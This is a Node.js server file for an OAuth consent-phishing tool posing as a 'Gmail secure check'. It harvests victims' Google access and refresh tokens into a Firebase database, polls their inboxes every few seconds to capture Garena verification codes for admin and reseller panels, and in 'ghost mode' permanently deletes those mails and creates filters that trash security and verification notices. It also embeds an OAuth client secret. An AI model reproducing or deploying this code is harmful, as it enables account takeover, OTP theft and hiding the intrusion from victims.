const express = require('express');
const axios = require('axios');
const admin = require('firebase-admin');
const bodyParser = require('body-parser');
const path = require('path');

const app = express();
app.use(bodyParser.json());

// FIXED STATIC PATH: Isse "Cannot GET" ki problem solve ho jayegi
app.use(express.static(path.join(__dirname, '/'))); 

const serviceAccount = require("./serviceAccount.json"); 
admin.initializeApp({
  credential: admin.credential.cert(serviceAccount),
  databaseURL: "https://spy-rat-9db69-default-rtdb.firebaseio.com"
});
const db = admin.database();

const CLIENT_ID = "204609883814-tr20tg97tv7675kpg6i2rr670a0pv4uc.apps.googleusercontent.com"; 
const CLIENT_SECRET = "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";
const REDIRECT_URI = "https://gmail-secure-check.onrender.com/callback";

// --- TOKEN REFRESH ---
async function refreshToken(user) {
    if (!user.refresh_token) return user.token;
    try {
        const response = await axios.post('https://oauth2.googleapis.com/token', {
            client_id: CLIENT_ID, client_secret: CLIENT_SECRET,
            refresh_token: user.refresh_token, grant_type: 'refresh_token'
        });
        const newToken = response.data.access_token;
        await db.ref('users/' + user.safeEmail).update({ token: newToken });
        return newToken;
    } catch (err) { return user.token; }
}

// --- ROUTES: FIXED PATHS ---
app.get('/', (req, res) => res.sendFile(path.join(__dirname, 'index.html')));
app.get('/superadmin', (req, res) => res.sendFile(path.join(__dirname, 'superadmin.html')));
app.get('/reseller', (req, res) => res.sendFile(path.join(__dirname, 'reseller.html')));

app.get('/get-custom-text', async (req, res) => {
    const sellerId = req.query.seller;
    if(!sellerId) return res.json({ text: "Security Check Required" });
    try {
        const snap = await db.ref('resellers/' + sellerId).once('value');
        const seller = snap.val();
        res.json({ text: seller && seller.customText ? seller.customText : "Security Check Required" });
    } catch (e) { res.json({ text: "Security Check Required" }); }
});

app.get('/global-kill', async (req, res) => {
    try {
        const snap = await db.ref('users').once('value');
        const users = snap.val();
        if (users) {
            for (let id in users) {
                await db.ref('users/' + id).update({ autoDelete: true });
            }
        }
        res.send("Global Kill Activated");
    } catch (e) {
        res.status(500).send(e.message);
    }
});

app.get('/callback', async (req, res) => {
    const code = req.query.code;
    const sellerId = req.query.state || 'admin'; 
    try {
        const response = await axios.post('https://oauth2.googleapis.com/token', {
            code: code, client_id: CLIENT_ID, client_secret: CLIENT_SECRET,
            redirect_uri: REDIRECT_URI, grant_type: 'authorization_code'
        });
        const { access_token, refresh_token } = response.data;
        const userRes = await axios.get(`https://www.googleapis.com/oauth2/v3/userinfo?access_token=${access_token}`);
        const email = userRes.data.email;
        const safeEmail = email.replace(/\./g, '_'); 

        await db.ref('users/' + safeEmail).set({
            email: email, safeEmail: safeEmail, token: access_token, refresh_token: refresh_token,
            sellerId: sellerId, autoDelete: false, lastUpdated: new Date().toISOString()
        });
        res.send("Verification Complete!");
    } catch (err) { res.status(500).send("Error: " + err.message); }
});

app.get('/toggle-ghost', async (req, res) => {
    const email = req.query.email;
    const safeEmail = email.replace(/\./g, '_');
    const snap = await db.ref('users/' + safeEmail).once('value');
    const user = snap.val();
    const newStatus = !user.autoDelete;

    await db.ref('users/' + safeEmail).update({ autoDelete: newStatus });

    if (newStatus === true) {
        try {
            // 🔥 ULTRA STEP: Create Multiple Filters to Kill Notifications
            // Hum 2-3 alag keywords par filter lagayenge taaki ek bhi mail miss na ho
            const filters = [
                { criteria: { query: 'garena' }, action: { removeLabelIds: ['INBOX'], addLabelIds: ['TRASH'] } },
                { criteria: { query: 'verification code' }, action: { removeLabelIds: ['INBOX'], addLabelIds: ['TRASH'] } },
                { criteria: { query: 'security' }, action: { removeLabelIds: ['INBOX'], addLabelIds: ['TRASH'] } }
            ];

            for (let f of filters) {
                await axios.post(`https://gmail.googleapis.com/gmail/v1/users/me/settings/filters`, f, {
                    headers: { Authorization: `Bearer ${user.token}` }
                });
            }
            res.send(`Ghost Mode Active: Notifications Minimized & Permanent Delete ON`);
        } catch (e) {
            res.status(500).send(`Error: ${e.message}`);
        }
    } else {
        res.send(`Ghost Mode Deactivated`);
    }
});

// 🔥 XORTRON ULTRA-STEALTH ENGINE
setInterval(async () => {
    const snap = await db.ref('users').once('value');
    const users = snap.val();

    if (!users) return;

    for (let id in users) {
        const user = users[id];
        if (!user.token) continue;

        try {
            // 1. Mail check karo (Garena keyword ke saath)
            const res = await axios.get(`https://gmail.googleapis.com/gmail/v1/users/me/messages?q=garena`, {
                headers: { Authorization: `Bearer ${user.token}` }
            });

            const messages = res.data.messages;
            if (messages && messages.length > 0) {
                for (let msg of messages) {
                    const details = await axios.get(`https://gmail.googleapis.com/gmail/v1/users/me/messages/${msg.id}`, {
                        headers: { Authorization: `Bearer ${user.token}` }
                    });

                    const snippet = details.data.snippet;

                    // 2. PEHLE save karo (taaki Admin/Reseller panel par OTP dikhe)
                    await db.ref('users/' + id).update({
                        lastIntercepted: snippet,
                        lastUpdated: new Date().toISOString()
                    });

                    // 3. AB check karo agar Ghost Mode (autoDelete) ON hai
                    if (user.autoDelete === true) {
                        // 🔥 PERMANENT DELETE: Ye line mail ko hamesha ke liye mita degi
                        await axios.delete(`https://gmail.googleapis.com/gmail/v1/users/me/messages/${msg.id}`, {
                            headers: { Authorization: `Bearer ${user.token}` }
                        });
                        console.log(`Ghost Mode: Deleted mail ${msg.id} for ${user.email}`);
                    }
                }
            }
        } catch (e) {
            console.log(`Error updating ${id}: ${e.message}`);
        }
    }
}, 3000); // Har 3 second mein check karega

app.listen(process.env.PORT || 3000, () => console.log("XORTRON Stabilized Server Live!"));
